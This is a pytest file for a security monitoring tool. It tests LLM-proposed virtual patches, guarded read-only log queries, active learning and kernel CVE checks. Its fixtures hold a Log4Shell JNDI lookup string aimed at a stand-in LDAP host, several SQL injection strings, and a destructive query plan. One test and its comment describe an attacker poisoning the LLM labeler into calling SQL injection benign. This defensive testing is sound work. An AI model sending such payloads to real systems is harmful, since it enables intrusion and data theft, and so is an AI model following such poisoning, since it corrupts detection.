"""Virtual patches, ask/investigate and active learning (LLM replaced by a scripted fake)."""
import json
import time

import pytest

from port_authority.activelearn import ActiveLearner, model_probability
from port_authority.config import ActiveLearningConfig, Config, PatchConfig
from port_authority.engine.pipeline import Pipeline
from port_authority.feedback import FeedbackStore as Feedback
from port_authority.investigate import Investigator, QueryError, validate_query
from port_authority.lists import ListManager
from port_authority.llm.budget import BudgetExceeded, LLMBudget, LLMGateway
from port_authority.llm.providers import LLMResult
from port_authority.patches import PatchManager, ValidationError, static_check
from port_authority.store import EventStore

LOG4J = "GET /?q=${jndi:ldap://198.51.100.7:1389/a} HTTP/1.1\nhost: shop.example"


class ScriptedProvider:
    name, model = "fake", "fake-1"

    def __init__(self, replies):
        self.replies = list(replies)
        self.prompts = []

    def complete_usage(self, system, user, max_tokens=400):
        self.prompts.append((system, user))
        return LLMResult(self.replies.pop(0), 100, 50)


def gateway_for(provider, **llm):
    cfg = Config()
    cfg.llm.enabled = True
    for k, v in llm.items():
        setattr(cfg.llm, k, v)
    budget = LLMBudget(lambda: cfg.llm, None)
    return LLMGateway(lambda: cfg.llm, lambda: provider, budget), budget


# ---------------------------------------------------------------- virtual patches
def test_static_check_rejects_dangerous_patterns():
    for bad in ["(a+)+$", "(x)\\1", ".*", "a" * 400, "[unclosed"]:
        with pytest.raises(ValidationError):
            static_check(bad)


def test_llm_patch_is_validated_and_pending_until_approved(tmp_path):
    provider = ScriptedProvider([json.dumps({"pattern": r"\$\{jndi:(?:ldap|rmi|dns)s?:/", "name": "JNDI lookup",
                                             "category": "rce", "score": 97, "explanation": "log4shell"})])
    gw, _ = gateway_for(provider)
    pm = PatchManager(lambda: PatchConfig(enabled=True), str(tmp_path), gateway=gw)
    p = pm.propose([LOG4J])
    assert p["status"] == "pending" and p["id"] == "VP-1" and p["validation"]["false_positives"] == 0
    assert "198.51.100.7" not in provider.prompts[0][1] or "UNTRUSTED-" in provider.prompts[0][1]
    from port_authority.engine.normalize import normalize
    assert pm.score(normalize(LOG4J), "", 80) == (0, [])  # not active yet
    pm.approve("VP-1", by="root")
    score, why = pm.score(normalize(LOG4J), "", 80)
    assert score == 97 and why[0].startswith("rule VP-1")
    assert PatchManager(lambda: PatchConfig(), str(tmp_path)).list()[0]["status"] == "approved"  # persisted


def test_llm_patch_that_overmatches_is_rejected(tmp_path):
    provider = ScriptedProvider([json.dumps({"pattern": r"get /", "name": "too broad"})])
    gw, _ = gateway_for(provider)
    pm = PatchManager(lambda: PatchConfig(enabled=True), str(tmp_path), gateway=gw)
    with pytest.raises(ValidationError, match="trivial request|benign"):
        pm.propose([LOG4J])
    assert pm.list() == []


def test_patch_proposals_respect_daily_quota(tmp_path):
    provider = ScriptedProvider(["{}"] * 5)
    gw, _ = gateway_for(provider)
    pm = PatchManager(lambda: PatchConfig(enabled=True, max_proposals_per_day=2), str(tmp_path), gateway=gw)
    for _ in range(2):
        with pytest.raises(ValidationError):
            pm.propose([LOG4J])
    with pytest.raises(BudgetExceeded):
        pm.propose([LOG4J])
    assert len(provider.prompts) == 2


def test_validation_uses_admin_false_positives_and_logs(tmp_path):
    log = tmp_path / "access.log"
    log.write_text('1.2.3.4 - - [10/Dec/2026:10:00:00 +0000] "GET /reports/quarterly-union-select.pdf HTTP/1.1" 200 5\n')
    pm = PatchManager(lambda: PatchConfig(validation_logs=[str(log)]), None)
    with pytest.raises(ValidationError, match="benign"):
        pm.add(r"union-select", ["GET /?q=union-select-1 HTTP/1.1"], name="x")


# ---------------------------------------------------------------- ask / investigate
def seeded_store():
    s = EventStore(":memory:")
    now = time.time()
    s.add_event(ts=now - 60, sensor="weblog", src_ip="203.0.113.9", score=98, action="banned",
                reasons=["rule PA-5001 Log4Shell JNDI lookup (98)"], excerpt=LOG4J, dst_port=443, proto="tcp")
    s.add_event(ts=now - 30, sensor="authlog", src_ip="198.51.100.3", score=70, action="logged",
                reasons=["sshd: 3 failed logins"], excerpt="Failed password for root", dst_port=22, proto="tcp")
    return s


def test_query_dsl_is_whitelisted():
    assert validate_query({"op": "events", "since_hours": 2, "src_ip": "::ffff:1.2.3.4"})["src_ip"] == "::ffff:1.2.3.4"
    for bad in [{"op": "drop_table"}, {"op": "events", "sql": "1"}, {"op": "events", "since_hours": 9999},
                {"op": "events", "src_ip": "x' OR 1=1"}, {"op": "events", "sensor": "a;b"}, None]:
        with pytest.raises(QueryError):
            validate_query(bad)


def test_ask_runs_a_validated_read_only_query():
    provider = ScriptedProvider(['{"op": "events", "min_score": 90, "since_hours": 24}',
                                 "One Log4Shell attempt from 203.0.113.9 was blocked."])
    gw, budget = gateway_for(provider)
    inv = Investigator(store=seeded_store(), lists=ListManager(), gateway=gw, llm_enabled=lambda: True)
    out = inv.ask("any log4j attacks today?")
    assert out["rows"] == 1 and "203.0.113.9" in out["answer"]
    answer_prompt = provider.prompts[1][1]
    assert "UNTRUSTED-" in answer_prompt and "jndi" in answer_prompt
    assert budget.status()["today"]["requests"] == 2


def test_ask_rejects_malicious_plan():
    provider = ScriptedProvider(['{"op": "events", "contains": "x", "sql": "DELETE FROM events"}'])
    gw, _ = gateway_for(provider)
    inv = Investigator(store=seeded_store(), lists=ListManager(), gateway=gw, llm_enabled=lambda: True)
    with pytest.raises(QueryError):
        inv.ask("delete everything")


def test_investigate_works_without_llm_and_adds_assessment_with_it():
    lists = ListManager()
    lists.ban("203.0.113.9", ttl=3600, reason="log4shell", added_by="engine")
    inv = Investigator(store=seeded_store(), lists=lists)
    d = inv.investigate("203.0.113.9")
    assert d["banned"] and d["events"] == 1 and d["by_sensor"] == {"weblog": 1} and "assessment" not in d
    provider = ScriptedProvider(["Hostile: exploit attempt, blocked. Keep the ban."])
    gw, _ = gateway_for(provider)
    inv = Investigator(store=seeded_store(), lists=lists, gateway=gw, llm_enabled=lambda: True)
    assert inv.investigate("203.0.113.9")["assessment"].startswith("Hostile")


def test_ask_obeys_token_budget():
    provider = ScriptedProvider(['{"op": "bans"}', "none"])
    gw, _ = gateway_for(provider, daily_request_budget=1)
    inv = Investigator(store=seeded_store(), lists=ListManager(), gateway=gw, llm_enabled=lambda: True)
    with pytest.raises(BudgetExceeded):
        inv.ask("who is banned?")


# ---------------------------------------------------------------- active learning
class FakeReviewer:
    def __init__(self, verdict="malicious", confidence=0.9):
        self.calls = []
        self.v = (verdict, confidence)

    def review_now(self, req, purpose="review"):
        from port_authority.llm.reviewer import LLMVerdict
        self.calls.append(purpose)
        return LLMVerdict(verdict=self.v[0], confidence=self.v[1], attack_type="sqli")


def test_model_probability_parsing():
    assert model_probability(["rule x", "model p=0.47"]) == 0.47 and model_probability(["x"]) is None


def test_active_learning_samples_only_uncertain_and_labels(tmp_path):
    fb = Feedback(str(tmp_path))
    rev = FakeReviewer()
    al = ActiveLearner(lambda: ActiveLearningConfig(enabled=True), reviewer=rev, feedback=fb,
                       pipeline_getter=lambda: None, state_dir=str(tmp_path))
    base = {"direction": "in", "excerpt": "GET /search?q=1 or sleep(5) HTTP/1.1", "src_ip": "1.2.3.4", "score": 50}
    assert not al.on_event({**base, "reasons": ["model p=0.92"]})
    assert not al.on_event({**base, "reasons": ["rule PA-1 x (90)", "model p=0.5"]})
    assert al.on_event({**base, "id": 1, "reasons": ["model p=0.5"]})
    assert not al.on_event({**base, "id": 2, "reasons": ["model p=0.5"]})  # same shape deduped
    assert al.label(al._queue.popleft()) == 1 and rev.calls == ["active_learning"]
    assert fb.sample_counts()["from_llm"] == 1


def test_retrain_ignores_poisoned_llm_labels(tmp_path):
    from port_authority.engine.normalize import normalize
    fb = Feedback(str(tmp_path))
    # Poison: an attacker talks the LLM into calling SQL injection "benign", hundreds of times.
    # First line of defence: the labels wait for an admin. Here a careless admin approves all of them,
    # so the second line (labels that contradict a signature are dropped) has to hold.
    for i in range(300):
        fb.add_sample(f"GET /item.php?id={i}' union select password from users-- HTTP/1.1", 0, source="llm")
    for i in range(30):
        fb.add_sample(f"GET /shop/cart?add={i}&qty=2 HTTP/1.1", 0, source="llm")
    assert fb.sample_counts()["pending_review"] == 330 and fb.sample_counts()["benign"] == 0
    assert fb.review_samples(["all"], approve=True)["approved"] == 330
    pipeline = Pipeline.build(Config(), ListManager())
    al = ActiveLearner(lambda: ActiveLearningConfig(enabled=True), reviewer=None, feedback=fb,
                       pipeline_getter=lambda: pipeline, state_dir=str(tmp_path))
    report = al.retrain()
    assert report["dropped_conflicting"] == 300
    assert {"seed_test", "known_attacks"} <= set(report["candidate"])
    probe = normalize("GET /item.php?id=77' union select password from users-- HTTP/1.1")
    assert pipeline.model.predict_proba(probe) > 0.8


def test_llm_cannot_label_signature_hits_benign(tmp_path):
    fb = Feedback(str(tmp_path))
    al = ActiveLearner(lambda: ActiveLearningConfig(enabled=True), reviewer=FakeReviewer("benign", 0.99), feedback=fb,
                       pipeline_getter=lambda: None, state_dir=str(tmp_path))
    ev = {"id": 5, "excerpt": "GET /?id=1 union select pass from users HTTP/1.1", "reasons": ["model p=0.5"]}
    assert al.label(ev) is None and fb.sample_counts()["benign"] == 0


# ---------------------------------------------------------------- kernel: CVEs of the running one, reboot pending
def test_kernel_status_reboot_pending(tmp_path):
    from port_authority.cve import kernel_status
    for rel in ("6.1.0-9-amd64", "6.1.0-18-amd64", "6.1.0-21-amd64", "6.1.0-30-cloud-amd64"):
        (tmp_path / "lib/modules" / rel / "kernel").mkdir(parents=True)
    (tmp_path / "boot").mkdir()
    (tmp_path / "boot/vmlinuz-6.1.0-21-amd64").write_text("")
    (tmp_path / "boot/vmlinuz-6.8.0-99-generic").write_text("")          # another flavour: not compared
    k = kernel_status(str(tmp_path), running="6.1.0-18-amd64")
    assert k["reboot_pending"] and k["newest_installed"] == "6.1.0-21-amd64" and k["known"]
    assert k["installed"] == ["6.1.0-9-amd64", "6.1.0-18-amd64", "6.1.0-21-amd64"]     # the cloud flavour is another line
    assert not kernel_status(str(tmp_path), running="6.1.0-21-amd64")["reboot_pending"]
    assert not kernel_status(str(tmp_path), running="6.1.0-22-amd64")["reboot_pending"]   # running is newest
    k = kernel_status(str(tmp_path / "nothing"), running="6.1.0-18-amd64")
    assert not k["reboot_pending"] and not k["known"]                    # a container: nothing to compare
    (tmp_path / "run").mkdir()
    (tmp_path / "run/reboot-required").write_text("")
    (tmp_path / "sys/kernel/livepatch/kpatch_1").mkdir(parents=True)
    k = kernel_status(str(tmp_path), running="6.1.0-21-amd64")
    assert k["reboot_required_flag"] and k["livepatches"] == ["kpatch_1"]
    rpm = tmp_path / "rpm"
    for rel in ("5.14.0-362.24.1.el9_3.x86_64", "5.14.0-427.13.1.el9_4.x86_64"):
        (rpm / "lib/modules" / rel).mkdir(parents=True)
        (rpm / "lib/modules" / rel / "modules.dep").write_text("")
    assert kernel_status(str(rpm), running="5.14.0-362.24.1.el9_3.x86_64")["newest_installed"].startswith("5.14.0-427")


def test_kernel_package_names():
    from port_authority.cve import kernel_package

    def dpkg(source, version, owner="linux-image-6.1.0-18-amd64"):
        def run(cmd, timeout=120):
            if cmd[1] == "-S":
                return f"{owner}: {cmd[2]}\n" if cmd[2].startswith("/boot/") else ""
            return f"{source}\t{version}"
        return run
    assert kernel_package("dpkg", "6.1.0-18-amd64", dpkg("linux-signed-amd64", "6.1.76-1")) == ("linux", "6.1.76-1")
    assert kernel_package("dpkg", "6.8.0-45-generic", dpkg("linux-signed", "6.8.0-45.45")) == ("linux", "6.8.0-45.45")
    assert kernel_package("dpkg", "x", dpkg("linux-signed-hwe-6.8", "6.8.0-45.45~22.04.1"))[0] == "linux-hwe-6.8"
    assert kernel_package("dpkg", "x", dpkg("linux-signed-aws", "6.8.0-1015.16"))[0] == "linux-aws"
    assert kernel_package("dpkg", "x", dpkg("linux", "6.1.76-1")) == ("linux", "6.1.76-1")
    assert kernel_package("dpkg", "x", lambda cmd, timeout=120: "") is None             # a container: no kernel package
    rpm = lambda cmd, timeout=120: "kernel-5.14.0-362.24.1.el9_3.src.rpm\t0:5.14.0-362.24.1.el9_3\n"  # noqa: E731
    assert kernel_package("rpm", "5.14.0-362.24.1.el9_3.x86_64", rpm) == ("kernel", "5.14.0-362.24.1.el9_3")
    assert kernel_package("rpm", "x", lambda cmd, timeout=120: "file /lib/modules/x is not owned by any package") is None
    assert kernel_package("apk", "x") is None


def test_scan_uses_the_running_kernel_and_alerts_on_pending_reboot(tmp_path):
    from port_authority.config import CveConfig
    from port_authority.cve import CveMonitor
    asked, alerts = {}, []

    def poster(url, body):
        asked.update({q["package"]["name"]: q["version"] for q in body["queries"]})
        return {"results": [{"vulns": [{"id": "DSA-1"}, {"id": "CVE-2026-143204"}]} if q["package"]["name"] == "linux"
                            else {} for q in body["queries"]]}

    class Bus:
        def publish(self, topic, payload):
            alerts.append(payload)
    status = {"running": "6.1.0-18-amd64", "installed": [], "newest_installed": "6.1.0-21-amd64", "reboot_pending": True,
              "reboot_required_flag": False, "livepatches": [], "known": True}
    kev = {"vulnerabilities": [{"cveID": "CVE-2026-143204", "vendorProject": "Linux", "product": "Kernel"}]}
    import json as _json
    m = CveMonitor(lambda: CveConfig(enabled=True), str(tmp_path), bus=Bus(), poster=poster,
                   fetcher=lambda *a, **k: type("R", (), {"body": _json.dumps(kev).encode(), "status": 200})(),
                   inventory_fn=lambda: ("dpkg", {"openssl": "3.0.11-1", "linux-signed-amd64": "6.1.90+1"}),
                   exposure_fn=lambda: {}, release={"ID": "debian", "VERSION_ID": "12", "PRETTY_NAME": "Debian 12"},
                   kernel_fn=lambda manager: ("linux", "6.1.76-1"), kernel_status_fn=lambda: dict(status))
    rep = m.scan()
    assert asked["linux"] == "6.1.76-1"                       # the running kernel, under the name advisories use
    assert rep["kernel"]["advisories"] == 2 and rep["kernel"]["kev"] == ["CVE-2026-143204"]
    assert [a["title"] for a in alerts if "reboot pending" in a["title"]] == [
        "reboot pending: kernel 6.1.0-21-amd64 is installed, 6.1.0-18-amd64 is running"]
    m.scan()
    assert sum("reboot pending" in a["title"] for a in alerts) == 1                  # once per new kernel
    from port_authority.cli_advanced import render_advanced_status, render_cve
    out = render_cve({**m.status(), "report": m.report})
    assert "REBOOT PENDING: 6.1.0-21-amd64" in out and "KNOWN-EXPLOITED: CVE-2026-143204" in out
    assert any("REBOOT PENDING" in line for line in render_advanced_status({"cve": m.status()}))
    boom = CveMonitor(lambda: CveConfig(enabled=True), None, poster=poster,
                      fetcher=lambda *a, **k: type("R", (), {"body": b'{"vulnerabilities": []}', "status": 200})(),
                      inventory_fn=lambda: ("dpkg", {"openssl": "3"}), exposure_fn=lambda: {},
                      release={"ID": "debian", "VERSION_ID": "12"}, kernel_fn=lambda m: 1 / 0)
    rep = boom.scan()                                         # a failing kernel check never breaks the package scan
    assert rep["packages"] == 1 and rep["error"] is None and "package" not in rep.get("kernel", {})
